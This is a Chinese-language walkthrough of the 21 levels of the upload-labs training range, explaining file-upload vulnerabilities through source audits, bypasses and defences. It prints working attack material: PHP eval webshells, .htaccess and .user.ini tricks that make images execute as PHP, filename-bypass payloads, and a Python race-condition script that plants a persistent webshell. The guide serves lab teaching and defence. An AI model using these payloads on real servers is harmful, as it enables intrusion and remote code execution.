---
title: "upload-labs 通关笔记：文件上传漏洞的21种打开方式"
date: 2026-12-01
draft: false
tags: ["upload-labs", "文件上传", "Web安全"]
categories: ["靶场"]
description: "upload-labs 21 关全流程笔记：源码审计、绕过思路、二次渲染/竞争/数组绕过与防御。"
---

> **免责声明**：本文仅用于授权靶场、教学与自身安全建设，请勿对未授权目标使用。文中 Payload 只在自己的实验环境验证。
>
> **环境说明**：本地 `upload-labs-master`（21 关），phpstudy + Apache + PHP 5.5.9；图片马/二次渲染关需要 GD、exif 扩展。不同版本/不同中间件的行为可能不同，**以源码和实际回显为准**。
>
> **编号说明**：upload-labs 历史上插入过新的 Pass-05，Docker 版与本地 master 的编号会差 1。本文按**本地 master 21 关**编号；文末附[编号对照](#7-编号对照)，看源码时不要被关卡号带偏。


## 0. 一张图看懂文件上传

文件上传漏洞不是一个点，而是一条链：
```text
前端 JS 校验
   ↓ 绕过：禁用JS/抓包改后缀
MIME 校验（Content-Type）
   ↓ 绕过：改multipart里的Content-Type
后缀校验（黑名单/白名单）
   ↓ 绕过：特殊后缀、.htaccess、.user.ini、大小写、点/空格、::$DATA、双写、%00
内容校验（文件头/getimagesize/exif_imagetype）
   ↓ 绕过：图片马 + 文件包含
重命名/二次渲染
   ↓ 绕过：竞争窗口、调色板/PLTE/IDAT、渲染库差异
解析/包含
   ↓ 最终执行：Apache多后缀、include、.user.ini自动包含
```

**做题顺序**：
1. 先传一个 `.php`，看返回什么。
2. 用`?action=show_code`查看源码 ，或者打开本地源码查看，进行审计分析。
3. 根据校验层选绕过，不要盲目尝试。
4. 上传成功后，确认文件真实路径和是否可解析执行。

---

## 1. 基础

### 1.1 成因
存在上传入口，上传后的文件可被服务器解析执行，上传后的文件路径可被访问。
根据以上三点可以详细划分：
- 只在前端做后缀/类型校验，服务端不校验。
- 信任客户端提交的`Content-Type`、文件名等用户可控参数。
- 黑名单不全，或只做简单替换，没有递归处理。
- 白名单校验了后缀，但保存路径/文件名可控，存在截断、路径穿越。
- 只校验文件头，不校验完整内容。
- 先落盘、后校验，校验失败再删除，留下竞争窗口。
- 二次渲染不彻底，或图片格式本身保留了可写区域。
- 上传目录可被Web访问且允许PHP解析，或站点存在文件包含。

### 1.2 类型

| 类型 | 典型表现 | 代表关卡 |
|---|---|---|
| 前端校验 | JS 检查后缀 | Pass-01 |
| MIME 校验 | 只信 `Content-Type` | Pass-02 |
| 黑名单不全 | 漏 `.phtml`、`.php3`、`.htaccess` | Pass-03、04 |
| 配置/包含 | `.htaccess`、`.user.ini` | Pass-04、05 |
| 系统特性 | 大小写、空格、点、`::$DATA` | Pass-06～10 |
| 字符串处理缺陷 | 双写、`deldot` 不严 | Pass-10、11 |
| 截断 | `%00`（PHP < 5.3.4） | Pass-12、13 |
| 内容校验 | 文件头、`getimagesize`、`exif` | Pass-14～16 |
| 二次渲染 | GD 重编码 | Pass-17 |
| 条件竞争 | 先存后删/先存后 rename | Pass-18 |
| 白名单 + 重命名 | MyUpload 类 | Pass-19 |
| 文件名可控 | `save_name` + `pathinfo` | Pass-20 |
| 数组绕过 | `save_name[]` | Pass-21 |


### 1. 3 常涉及函数
做题过程中总结出以下常使用的函数，可以进行以下了解，帮助更好的审计分析源码

| 函数/变量                                     | 作用             | 参数/返回值要点                                |
| ----------------------------------------- | -------------- | --------------------------------------- |
| `$_FILES['upload_file']`                  | 上传文件信息         | `name`、`type`、`tmp_name`、`error`、`size` |
| `move_uploaded_file($from,$to)`           | 移动上传临时文件       | 会检查 `is_uploaded_file`；不校验后缀/内容         |
| `is_uploaded_file($file)`                 | 是否为 HTTP 上传文件  | 防止移动本地文件                                |
| `file_exists($path)`                      | 路径是否存在         | 目录/文件都返回 true                           |
| `basename($path)`                         | 取路径最后一段        | 可去掉目录部分                                 |
| `pathinfo($path, PATHINFO_EXTENSION)`     | 取扩展名           | 对 `/.`、末尾点等有特殊结果                        |
| `strrchr($str,'.')`                       | 返回最后一个 `.` 到结尾 | 常配合 `substr` 取后缀                        |
| `substr($str,$start,$len)`                | 截取字符串          | `%00` 截断常配合                             |
| `trim($str)`                              | 去首尾空白          | 防末尾空格                                   |
| `strtolower($str)`                        | 转小写            | 防大小写                                    |
| `str_ireplace($search,$replace,$subject)` | 不区分大小写替换       | 双写绕过常针对它                                |
| `in_array($needle,$haystack,$strict)`     | 数组中查找          | 默认松散比较，PHP 5 有类型混淆                      |
| `explode($sep,$str)`                      | 拆字符串为数组        | 返回连续数字键数组                               |
| `end($arr)` / `reset($arr)`               | 指针移到最后/最前并返回值  | 按插入顺序，不是按最大/最小键                         |
| `count($arr)`                             | 元素个数           | 空值元素也算一个                                |
| `getimagesize($file)`                     | 解析图片并返回信息      | 会尝试解析整个图像流                              |
| `exif_imagetype($file)`                   | 读文件头判断类型       | 只读前几个字节，不验证完整性                          |
| `imagecreatefromgif/png/jpeg`             | 从图片创建 GD 资源    | 解析失败返回 false                            |
| `imagegif/png/jpeg`                       | 把 GD 资源重新编码    | 会丢掉附加数据/元数据                             |
| `rename($from,$to)`                       | 重命名/移动         | 同目录内是原子操作                               |
| `unlink($file)`                           | 删除文件           | 删除失败会留文件                                |
| `include $file`                           | 包含并执行          | 不看后缀，只看内容里的 PHP 标签                      |

### 1.5 判断流程

```text
1.传.php被前端拦？         ->禁用JS/改后缀抓包
2.不被前端拦，报类型错误    ->改Content-Type
3.报后缀不允许             ->试.phtml/.php3/.php5/.pht/.phar
                          ->试.htaccess / .user.ini
                            ->试大小写/点/空格/::$DATA/双写/%00
4.报文件内容/图片错误       ->图片马 + include
5.上传成功但被重命名/渲染    ->找竞争窗口/二次渲染保留区
6.有save_name/数组参数     ->文件名可控/数组绕过
```

---

## 2. 靶场实战

### Pass-01 前端 JS 校验

**考点**：校验只在前端，服务端没有校验。

直接上传 `.php`，浏览器弹窗提示类型不允许；查看页面源码能看到 JS 的 `checkFile()`。三种绕过：

1. 浏览器设置里禁用 JavaScript（最简单）。
2. 把 `shell.php` 改成 `shell.jpg` 上传，Burp 抓包把文件名改回 `shell.php`。
3. 给 JS 打断点，改 `whitelist` 数组（炫技，不常用）。

![图01](images/01.png)

![图02](images/02.png)

上传成功后页面回显图片，右键“在新标签页打开”，访问到 `.php` 就会执行：

![图03](images/03.png)

![图04](images/04.png)

**源码**：服务端只做了 `move_uploaded_file`，没有任何后缀/类型检查。

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $temp_file = $_FILES['upload_file']['tmp_name'];
        $img_path = UPLOAD_PATH . '/' . $_FILES['upload_file']['name'];
        if (move_uploaded_file($temp_file, $img_path)) {
            $is_upload = true;
        } else {
            $msg = '上传出错！';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

### Pass-02 MIME 类型校验

**考点**：服务端只信 `$_FILES['upload_file']['type']`，也就是 multipart 里的 `Content-Type`。

上传 `.php` 提示“文件类型不正确”；Burp 抓包，把**文件 part** 的 `Content-Type` 改成 `image/jpeg` / `image/png` / `image/gif` 即可。注意不要改到 HTTP 请求头里的 `Content-Type: multipart/form-data`。

![图05](images/05.png)

![图06](images/06.png)

发包后浏览器还会自动发一个 GET 去加载图片，放行即可；图片打不开是正常的，拿到路径后用蚁剑连接。

![图07](images/07.png)

![图08](images/08.png)

**源码**：

```php
if (($_FILES['upload_file']['type'] == 'image/jpeg')
 || ($_FILES['upload_file']['type'] == 'image/png')
 || ($_FILES['upload_file']['type'] == 'image/gif')) {
    // move_uploaded_file ...
} else {
    $msg = '文件类型不正确,请重新上传！';
}
```

`type` 由客户端 multipart 决定，可伪造，不能作为安全依据。

### Pass-03 黑名单只含 php

**考点**：黑名单只写了 `.asp/.aspx/.php/.jsp`，漏了 Apache 可能解析的其他后缀。

```php
$deny_ext = array('.asp','.aspx','.php','.jsp');
$file_name = trim($_FILES['upload_file']['name']);
$file_name = deldot($file_name);                 // 去掉末尾的点
$file_ext  = strrchr($file_name, '.');           // 取最后一个点及之后
$file_ext  = strtolower($file_ext);              // 转小写
$file_ext  = str_ireplace('::$DATA', '', $file_ext);
$file_ext  = trim($file_ext);                    // 去首尾空白
if (!in_array($file_ext, $deny_ext)) {
    $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000,9999).$file_ext;
    // move_uploaded_file ...
}
```

可以试 `.phtml`、`.php3`、`.php4`、`.php5`、`.pht`、`.phtm`、`.phar` 等。

> 注意：这些后缀能不能被解析，取决于 Apache 的 `AddHandler`/`AddType` 配置；Nginx 默认不认。靶场是故意配的，现实里不要想当然。

![图09](images/09.png)

如果 `.phtml` 不执行，先确认 `httpd.conf` 里有没有 `AddHandler application/x-httpd-php .php .phtml` 之类。

### Pass-04 黑名单 + `.htaccess`

**考点**：黑名单过滤了常见后缀，但没过滤 `.htaccess`，且上传目录允许 `.htaccess` 生效（`AllowOverride All`）。

`.htaccess` 是 Apache 的目录级配置，只在 Apache + `AllowOverride All` 下生效，Nginx 不识别。常用写法：

```apache
# 把 .jpg 当 PHP 解析
AddType application/x-httpd-php .jpg

# 绑定 PHP 处理器（老 PHP 5 常用）
AddHandler php5-script .jpg

# 当前目录所有文件都交给 PHP（危险，谨慎）
SetHandler application/x-httpd-php
```

步骤：

1. 上传内容为 `AddType application/x-httpd-php .jpg` 的 `.htaccess`。
2. 上传 `shell.jpg`（内容是一句话木马）。
3. 访问 `upload/shell.jpg`，会被当 PHP 执行。

![图10](images/10.png)

![图12](images/12.png)

**补充**：源码黑名单里 `php1` 没有带点（写成了 `php1` 而不是 `.php1`），所以直接传 `.php1` 也可能过；这是黑名单书写错误，不是通用技巧。

![图13](images/13.png)

`%00` 截断也可尝试（PHP < 5.3.4、`magic_quotes_gpc=Off`），但本机 PHP 5.5.9 不行。

### Pass-05 黑名单包含 `.htaccess`，用 `.user.ini`

**考点**：`.htaccess` 被禁，但 `.user.ini` 没禁。

`.user.ini` 是 PHP 的目录级配置（PHP 5.3.0+），CGI/FastCGI 模式生效，Apache mod_php 下**不生效**。默认 `user_ini.cache_ttl=300` 秒，所以改完要等约 5 分钟，或重启 PHP-FPM。

前提：同目录下要有一个**能正常访问的 PHP 文件**来触发包含。

```ini
; 执行 PHP 前先包含
auto_prepend_file=shell.jpg

; 执行 PHP 后再包含
auto_append_file=shell.jpg
```

步骤：

1. 上传 `.user.ini`，内容 `auto_prepend_file=shell.jpg`。
2. 上传 `shell.jpg`（一句话木马）。
3. 等 5 分钟，访问同目录下任意 `.php` 文件，触发自动包含。

![图14](images/14.png)

![图15](images/15.png)

![图16](images/16.png)

**一句话总结**：黑名单禁了 `.htaccess` → 没随机重命名 → 传 `.user.ini` 配自动包含 → 传图片马 → 等 5 分钟 → 访问同目录 PHP 触发。

### Pass-06 大小写绕过

**考点**：代码没有 `strtolower()`，黑名单只写小写。

上传 `shell.PHp`、`shell.PHp5` 等。Windows 文件系统不区分大小写，Apache 也按 `.php` 解析；Linux 下要看 Apache 配置是否大小写敏感。

![图17](images/17.png)

### Pass-07 文件名末尾空格

**考点**：没有 `trim()`；Windows 会去掉文件名末尾的空格/点。

Burp 抓包，把文件名改成 `shell.php `（末尾一个空格）。Windows 落盘为 `shell.php`，Linux 会保留空格。

![图18](images/18.png)

![图19](images/19.png)

![图20](images/20.png)

### Pass-08 文件名末尾加点

**考点**：没有 `deldot()`；Windows 会去掉末尾的点。

抓包改文件名 `shell.php.`，Windows 落盘 `shell.php`。

![图21](images/21.png)

![图22](images/22.png)

### Pass-09 `::$DATA`

**考点**：Windows NTFS 的备用数据流。

文件名改成 `shell.php::$DATA`，Windows 会把它当作 `shell.php` 的默认数据流，落盘仍是 `shell.php`。访问时把 `::$DATA` 去掉，否则 403。

![图23](images/23.png)

![图24](images/24.png)

![图25](images/25.png)

![图26](images/26.png)

### Pass-10 `. .` 与 `deldot`

**考点**：`deldot()` 只删最后一个点，配合 `trim()` 去空格，仍然能留下一个点。

```php
function deldot($s){
    for($i = strlen($s)-1; $i>0; $i--){
        $c = substr($s,$i,1);
        if($i == strlen($s)-1 and $c != '.') return $s;
        if($c != '.') return substr($s,0,$i+1);
    }
}
```

文件名 `shell.php. .`：

- `deldot` 只能处理最后一个点；
- `trim` 去掉末尾空格；
- 最后留下 `shell.php.`，Windows 再去掉点 → `shell.php`。

![图27](images/27.png)

![图28](images/28.png)

### Pass-11 双写绕过

**考点**：`str_ireplace($deny_ext, "", $file_name)` 只替换一次，不递归。

```php
$deny_ext = array("php","php5","php4","php3","php2","html","htm","phtml","pht",
                  "jsp","jspa","jspx","jsw","jsv","jspf","jtml",
                  "asp","aspx","asa","asax","ascx","ashx","asmx","cer","swf","htaccess","ini");
$file_name = trim($_FILES['upload_file']['name']);
$file_name = str_ireplace($deny_ext, "", $file_name);
```

传 `shell.pphphp`：替换掉中间的 `php` 后，剩下的字符又拼成 `php`，最终落盘 `shell.php`。

### Pass-12 `%00` 截断（GET 路径）

**考点**：保存路径来自 `$_GET['save_path']`，PHP < 5.3.4 时空字节截断。

```php
$ext_arr = array('jpg','png','gif');
$file_ext = substr($_FILES['upload_file']['name'], strrpos($_FILES['upload_file']['name'],".")+1);
if (in_array($file_ext, $ext_arr)) {
    $img_path = $_GET['save_path']."/".rand(10,99).date("YmdHis").".".$file_ext;
    move_uploaded_file($temp_file, $img_path);
}
```

抓包把 `save_path` 改成 `../upload/shell.php%00`，GET 会自动 URL 解码，`%00` 变成空字节，后面的随机名被截断，最终写入 `../upload/shell.php`。

![图29](images/29.png)

![图30](images/30.png)

![图31](images/31.png)

> 条件：PHP < 5.3.4、`magic_quotes_gpc=Off`。PHP 5.5.9 已经修复，不要死磕。

### Pass-13 `%00` 截断（POST 请求体）

**考点**：和 Pass-12 一样，但路径来自 `$_POST['save_path']`，POST 不会自动 URL 解码。

抓包把 `save_path` 写成 `../upload/shell.php%00`，然后在 Burp 里选中 `%00`，右键 `Convert selection → URL → URL-decode`，把它变成真正的空字节；或者直接在 Hex 里把 `25 30 30` 改成 `00`。

![图32](images/32.png)

![图33](images/33.png)

![图34](images/34.png)

### Pass-14 只检查前两个字节

**考点**：`getReailFileType()` 只读前 2 字节判断类型，不验证完整图片。

```php
function getReailFileType($filename){
    $file = fopen($filename, "rb");
    $bin = fread($file, 2);
    fclose($file);
    $strInfo = @unpack("C2chars", $bin);
    $typeCode = intval($strInfo['chars1'].$strInfo['chars2']);
    switch($typeCode){
        case 255216: return 'jpg';   // FF D8
        case 13780:  return 'png';   // 89 50
        case 7173:   return 'gif';   // GIF
        default:     return 'unknown';
    }
}
```

常见文件头：

| 类型 | 十六进制 | ASCII |
|---|---|---|
| JPEG | `FF D8 FF` | — |
| PNG | `89 50 4E 47 0D 0A 1A 0A` | `.PNG....` |
| GIF | `47 49 46 38 39 61` | `GIF89a` |

制作图片马：

```bash
copy /b 1.jpg + shell.php shell.jpg
```

或用 010 Editor 把 PHP 代码追加到图片末尾。

![图35](images/35.png)

![图36](images/36.png)

![图37](images/37.png)

上传后拿到路径，再用靶场根目录的 `include.php` 包含：

```php
$file = $_GET['file'];
if(isset($file)) include $file;
```

![图38](images/38.png)

![图39](images/39.png)

> 小图成功率更高；图片太大时 GD/包含可能超时。

### Pass-15 `getimagesize()`

**考点**：`getimagesize()` 会解析图片结构，但不会阻止图片里藏 PHP 代码。

```php
$info = getimagesize($filename);
$ext  = image_type_to_extension($info[2]); // 1=gif 2=jpg 3=png
if (stripos($types, $ext) >= 0) return $ext;
```

同样用图片马 + `include.php`。`getimagesize` 比只读文件头严格，但图片马本身是合法图片，所以能过。

![图40](images/40.png)

### Pass-16 `exif_imagetype()`

**考点**：`exif_imagetype()` 只读文件头（Magic Number），不验证图片完整性。

```php
$image_type = exif_imagetype($filename);
switch ($image_type) {
    case IMAGETYPE_GIF:  return "gif";
    case IMAGETYPE_JPEG: return "jpg";
    case IMAGETYPE_PNG:  return "png";
    default:             return false;
}
```

需要开启 `php_exif` 扩展（小皮面板里勾选，重启）。

最简木马：直接在 PHP 代码前加 `GIF89a`，Burp 改包：

```text
GIF89a
<?php @eval($_POST['cmd']);?>
```

上传后 `include.php?file=upload/xxx.gif` 执行。

![图41](images/41.png)

![图42](images/42.png)

### Pass-17 二次渲染

**考点**：服务端用 GD 把图片重新编码（`imagecreatefromgif` → `imagegif`），追加在文件末尾的 PHP 代码会被丢掉。需要把代码放进**重新编码后仍然保留**的区域。

```php
$fileext  = substr(strrchr($filename,"."),1);
$target_path = UPLOAD_PATH.'/'.basename($filename);

if (($fileext == "gif") && ($filetype == "image/gif")) {
    if (move_uploaded_file($tmpname, $target_path)) {
        $im = imagecreatefromgif($target_path);
        if ($im == false) {
            $msg = "该文件不是gif格式的图片！";
            @unlink($target_path);
        } else {
            srand(time());
            $newfilename = strval(rand()).".gif";
            $img_path = UPLOAD_PATH.'/'.$newfilename;
            imagegif($im, $img_path);
            @unlink($target_path);
            $is_upload = true;
        }
    }
}
```

**GIF 思路**：GIF 有全局颜色表（GCT），GD 重新编码时会保留。把 PHP 代码写进 GCT。
GIF 结构：
```text
0x00–0x05  GIF89a
0x06–0x0C  Logical Screen Descriptor
0x0D 开始  Global Color Table（长度 = 3 × 2^(N+1)，N = packed & 0x07）
```

以一张 `packed=0x84` 的 GIF 为例：32 色 → GCT 96 字节 → `0x0D–0x6C`。把 `<?php ... ?>` 覆盖到 `0x0D` 开始的位置，重新上传；GD 渲染后，GCT 里的代码还在，再用 `include.php?file=upload/<rand>.gif` 执行。

操作步骤：
1. 上传一张正常 GIF，拿到渲染后的 `../upload/<rand>.gif`，下载。
2. 用 010 Editor 对比原图和渲染图（Tools → Compare Files），找**未变区域**，通常就是GCT。
3. 在原图的GCT区域写入payload，重新上传。
4. 下载新渲染图，确认 `<?php` 还在，且后面的字节是连续的代码。
5. `include.php?file=upload/<新rand>.gif` 执行。

![二次渲染对比](images/17-render-1.png)

![二次渲染执行](images/17-render-2.png)

**坑点**：
1. **`short_open_tag=On`**：如果 GIF 二进制里恰好有 `3C 3F`（`<?`），PHP 会把后面的二进制当 PHP 解析，报 `Unexpected character in input: '' (ASCII=23)`。解决：`php.ini` 里 `short_open_tag=Off`，重启 Apache；或者换一张二进制里没有 `<?` 的图。

PNG/JPG比较麻烦，推荐使用GIF。


### Pass-18 条件竞争（先 move 后 unlink）
**考点**：文件先落到服务器，再判断后缀；不合规才 `unlink`。在 `move` 和 `unlink` 之间访问文件即可执行。
```php
$ext_arr = array('jpg','png','gif');
$file_name = $_FILES['upload_file']['name'];
$temp_file = $_FILES['upload_file']['tmp_name'];
$file_ext  = substr($file_name, strrpos($file_name,".")+1);
$upload_file = UPLOAD_PATH . '/' . $file_name;

if (move_uploaded_file($temp_file, $upload_file)) {
    if (in_array($file_ext, $ext_arr)) {
        $img_path = UPLOAD_PATH . '/'. rand(10, 99).date("YmdHis").".".$file_ext;
        rename($upload_file, $img_path);
        $is_upload = true;
    } else {
        $msg = "只允许上传.jpg|.png|.gif类型文件！";
        unlink($upload_file);   // 漏洞点
    }
}
```
利用：上传 `shell.php`，同时高频访问 `upload/shell.php`。窗口是 `move` 到 `unlink` 之间，脚本要“上传线程 + 访问线程”同时跑。

![竞争小马](images/18-race-1.png)

![竞争成功](images/18-race-2.png)

Python 脚本骨架：
```python
import io, threading, requests
from requests.adapters import HTTPAdapter

UPLOAD_URL = "http://target/Pass-18/index.php"
CHECK_URL  = "http://target/upload/shell.php"
PAYLOAD    = b'<?php echo "HIT42"; file_put_contents(__DIR__."/pwn.php", \'<?php @eval($_POST["c"]);?>\'); ?>'

def sess(n):
    s = requests.Session()
    s.mount("http://", HTTPAdapter(pool_connections=n, pool_maxsize=n, max_retries=0))
    return s

up, ac = sess(24), sess(60)
stop = threading.Event()

def uploader():
    while not stop.is_set():
        try:
            up.post(UPLOAD_URL,
                    files={"upload_file": ("shell.php", io.BytesIO(PAYLOAD), "application/octet-stream")},
                    data={"submit": "1"}, timeout=(2,3))
        except Exception:
            pass

def grabber():
    while not stop.is_set():
        try:
            r = ac.get(CHECK_URL, timeout=(2,3))
            if b"HIT42" in r.content:
                print("[+] hit"); stop.set(); return
        except Exception:
            pass
```

要点：

- 访问线程要**多于**上传线程；窗口只有毫秒级。
- 命中一次就够：payload 里直接写一个持久 `pwn.php`，避免只拿到一次执行。
- 用 `b"HIT42" in r.content`，不要只看状态码。

### Pass-19 白名单 + 重命名（MyUpload 类）
**考点**：`MyUpload` 白名单校验扩展名，然后 `move` → `rename`。有两个可利用点：
1. **竞争**：`move` 和 `rename` 之间，文件还叫原始文件名。
2. **文件包含**：`MyUpload` 不校验内容，上传一个内容为 PHP、后缀为白名单的 `.7z` 文件，再 `include` 它。
注意一个关键细节，上传后是直接拼接的，`upload` 不是目录名，它和 `shell.php.7z` 拼接在一起，文件落到**网站根目录**，名字是 `uploadshell.php.7z`。`rename` 后变成 `upload<时间戳>.7z`。

**条件竞争**：
- 上传 `shell.php.7z`，在 `move` 和 `rename` 之间访问 `uploadshell.php.7z`。
- 这要求 Apache 把 `.php.7z` 按 PHP 解析（`AddHandler`）；本地 phpstudy 不一定能成功。
- 访问 URL 是 `/upload-labs-master/uploadshell.php.7z`，不是 `/upload/shell.php.7z`。


### Pass-20 文件名可控 + `pathinfo`

**考点**：保存文件名来自 `$_POST['save_name']`，`pathinfo()` 取扩展名后只做黑名单，没有 `strtolower`、`trim`、`deldot`。

```php
$deny_ext = array("php","php5","php4","php3","php2","html","htm","phtml","pht",
                  "jsp","jspa","jspx","jsw","jsv","jspf","jtml",
                  "asp","aspx","asa","asax","ascx","ashx","asmx","cer","swf","htaccess");

$file_name = $_POST['save_name'];
$file_ext  = pathinfo($file_name, PATHINFO_EXTENSION);

if (!in_array($file_ext, $deny_ext)) {
    $img_path = UPLOAD_PATH . '/' . $file_name;
    move_uploaded_file($temp_file, $img_path);
}
```

绕过方式：

| 方法 | `save_name` | 适用 |
|---|---|---|
| `/.` | `shell.php/.` | **Linux/Windows 都行，首选** |
| 末尾点 | `shell.php.` | Windows |
| 末尾空格 | `shell.php ` | Windows |
| `::$DATA` | `shell.php::$DATA` | Windows NTFS |
| 大小写 | `shell.PHP` | 看 Apache 配置，Linux 不保险 |
| `%00` | `shell.php%00.jpg` | PHP < 5.3.4，5.5.9 不行 |

`/.` 的原理：`pathinfo("shell.php/.", PATHINFO_EXTENSION)` 的 basename 是 `.`，扩展名为空，过黑名单；`move_uploaded_file` 会忽略末尾的 `/.`，实际写成 `shell.php`。

![Pass-20 源码提示](images/20-source.png)

![Pass-20 上传](images/20-upload.png)

> 路径是 `UPLOAD_PATH . '/'`，文件在 `upload/` 目录，不是 Pass-19 的 `uploadshell.php.7z`。

### Pass-21 数组绕过

**考点**：`save_name` 可以是数组，代码用 `end()` 校验后缀，却用 `reset()` + `$file[count()-1]` 拼文件名。数组的“插入顺序”和“数字下标”可以指向不同元素。

```php
$file = empty($_POST['save_name']) ? $_FILES['upload_file']['name'] : $_POST['save_name'];
if (!is_array($file)) {
    $file = explode('.', strtolower($file));
}
$ext = end($file);
if (!in_array($ext, array('jpg','png','gif'))) { reject; }
$file_name = reset($file) . '.' . $file[count($file) - 1];
```

**为什么会有数组**：HTTP 表单字段名支持 `save_name[0]`、`save_name[2]` 这种写法，PHP 会把它解析成 `$_POST['save_name']` 数组。正常表单发的是字符串，Burp 改字段名即可。

```text
save_name[]=a&save_name[]=b      → ['a','b']
save_name[0]=a&save_name[2]=b    → [0=>'a', 2=>'b']
```

关键函数：

- `end($file)`：按**插入顺序**取最后一个元素；
- `reset($file)`：按插入顺序取第一个元素；
- `count($file)`：元素个数；`$file[count()-1]` 是**数字下标**，可能与 `end()` 指向不同元素。

Payload：

```text
(1) Windows 末尾点：
save_name[0]=shell.php
save_name[2]=png
→ shell.php.  （Windows 去点 → shell.php；Linux 不执行）

(2) 两元素跨平台：
save_name[1]=php
save_name[2]=png
→ php.php

(3) 三元素跨平台（推荐）：
save_name[0]=shell
save_name[2]=php
save_name[3]=jpg
→ shell.php
```

以 (3) 为例，数组 `[0=>'shell', 2=>'php', 3=>'jpg']`：

- `count=3`，`count-1=2` → `$file[2]='php'`
- `end` = key 3 = `jpg` → 过白名单
- `reset` = key 0 = `shell`
- 拼出 `shell.php`

注意：**`save_name[1]` 要空出来**。如果多传一个空的 `save_name[1]`，数组变成 4 个元素，`count-1=3` 指向 `jpg`，最终拼成 `shell.jpg`。

![Pass-21 请求](images/21-3.png)

![Pass-21 执行](images/21-4.png)

> 标准 writeup 的 `[0]=shell.php, [2]=png` 得到的是 `shell.php.`，只在 Windows 生效；目标可能是 Linux 时，用 (2) 或 (3)。

---

## 3. 绕过类型索引

| 关卡 | 校验/特性 | 绕过 | 条件 |
|---|---|---|---|
| 01 | 前端 JS | 禁用 JS / 抓包改后缀 | 无 |
| 02 | MIME（`type`） | 改 multipart `Content-Type` | 无 |
| 03 | 黑名单不全 | `.phtml`、`.php3`、`.php5`、`.pht`、`.phar` | Apache 配置解析 |
| 04 | 未禁 `.htaccess` | `AddType`/`AddHandler` | Apache + `AllowOverride All` |
| 05 | 未禁 `.user.ini` | `auto_prepend_file` | CGI/FastCGI；等 5 分钟 |
| 06 | 未转小写 | `.PHp`、`.PHp5` | Windows 或 Apache 大小写不敏感 |
| 07 | 未 `trim` | 末尾空格 | Windows |
| 08 | 未 `deldot` | 末尾点 | Windows |
| 09 | 未过滤 `::$DATA` | `shell.php::$DATA` | Windows NTFS |
| 10 | `deldot` 不严 | `shell.php. .` | Windows |
| 11 | 单次 `str_ireplace` | `shell.pphphp` | 无 |
| 12 | 路径可控 + 白名单 | `save_path=../upload/shell.php%00` | PHP < 5.3.4；GET 自动解码 |
| 13 | 路径可控 + POST | `%00` 手动 URL 解码 | PHP < 5.3.4 |
| 14 | 只读前 2 字节 | 图片马 + include | 有包含点 |
| 15 | `getimagesize` | 图片马 + include | 有包含点 |
| 16 | `exif_imagetype` | `GIF89a` + PHP + include | 开 `php_exif` |
| 17 | GD 二次渲染 | GIF GCT / PNG PLTE/IDAT / JPG 脚本 + include | GD；注意 `short_open_tag` |
| 18 | 先 move 后 unlink | 竞争访问 | 高并发 |
| 19 | MyUpload 白名单 + rename | 竞争 `uploadshell.php.7z`，或 `.7z` 内容为 PHP + include | 路径无斜杠 |
| 20 | `save_name` + `pathinfo` | `shell.php/.`；Windows 可 `shell.php.` | `/.` 跨平台 |
| 21 | `save_name` 数组 | `[0]=shell,[2]=php,[3]=jpg` | key 1 必须空 |

---

## 4. 防御建议

1. **服务端校验真实类型**：`finfo_file()`、`getimagesize()`，不要用 `$_FILES['type']`。
2. **白名单 + 严格比较**：`in_array($ext, $allow, true)`，先 `strtolower`、`trim`、`basename`。
3. **服务端生成文件名**：随机名 + 固定扩展名，不信任 `save_name`。
4. **禁止上传目录执行**：Apache `php_admin_flag engine off`；Nginx `location ~ \.php$ { deny all; }`。
5. **限制 `open_basedir`**，上传目录与 Web 根隔离。
6. **不要依赖 `%00`、大小写、末尾点等“修复”**：这些是历史遗留，现代 PHP 已修复一部分，但不要赌。
7. **二次渲染不是万能**：GIF 调色板、PNG PLTE/IDAT 都可能保留 payload；渲染后还要做内容检测。
8. **有包含点就要警惕**：`include($_GET['file'])` 是文件上传的“放大器”，能关就关。

---

## 5. 总结

1. **先判断，再动手**：前端、MIME、后缀、内容、重命名，一层层排除，不要一上来就爆破。
2. **源码优先**：`?action=show_code` 或直接读文件，确认黑/白名单、是否 `strtolower`/`trim`/`deldot`、是否随机重命名、是否二次渲染。
3. **条件很重要**：`%00` 看 PHP 版本，`.htaccess` 看 Apache + `AllowOverride`，`.user.ini` 看 CGI/FastCGI，末尾点/空格/`::$DATA` 看 Windows。
4. **路径要实测**：上传成功后，看 `<img src>` 或响应里的真实路径；`UPLOAD_PATH` 带不带 `/`、有没有 `upload` 前缀，都会影响访问 URL。
5. **解析/包含是最后一公里**：图片马本身不执行，必须有 include、`.user.ini`、Apache 多后缀或配置错误。
6. **竞争要并发**：单线程“上传→访问”永远抢不到；上传线程和访问线程要同时跑，可写持久化shell。
---

## 6. 常见坑

- **`short_open_tag=On`**：文件二进制里有 `<?` 会被当 PHP 解析，报 `ASCII=23`；处理图片马/二次渲染时先关掉。
- **`UPLOAD_PATH` 少斜杠**：`"../upload" + "shell.php.7z"` = `"../uploadshell.php.7z"`，文件在网站根目录，不是 `upload/`。
- **`count()` 数元素个数**：空值元素也算；多一个 `save_name[1]` 就会把 `count-1` 顶到下一个 key。
- **`end()` 按插入顺序**：不是按最大 key；字段顺序会影响结果。
- **`in_array` 默认松散比较**：PHP 5 下 `0 == 'jpg'` 为真，PHP 8 下不是；写代码要加 `true`。
- **`%00` 不是万能**：PHP 5.3.4+ 已修复；POST 里还要手动解码。
- **`.htaccess` 不是万能**：Nginx 不认；Apache 要 `AllowOverride All`。
- **`.user.ini` 不是万能**：mod_php 不生效；默认 5 分钟缓存。
- **图片马不是万能**：没有包含点/解析配置，图片马只是图片。
- **末尾点/空格/`::$DATA`/大小写**：很多是 Windows 专属，目标可能是 Linux 时不要优先用。

---

## 7. 编号对照

> upload-labs 插入过新的 Pass-05，Docker 版/旧版与本地 master 的编号会差 1。**以源码和 `?action=show_code` 为准**。

| 关卡内容 | 旧版 20 关 / Docker | 本地 master 21 关 |
|---|---|---|
| 二次渲染 | Pass-16 | Pass-17 |
| 条件竞争（先 move 后 unlink） | Pass-17 | Pass-18 |
| MyUpload（白名单 + rename） | Pass-18 | Pass-19 |
| `save_name` + `pathinfo` | Pass-19 | Pass-20 |
| 数组绕过 | Pass-20 | Pass-21 |

Pass-17 条件竞争和Pass-17二次渲染同时出现，一个是 Docker/旧版编号，一个是本地 master 编号。

---

## 8. 参考

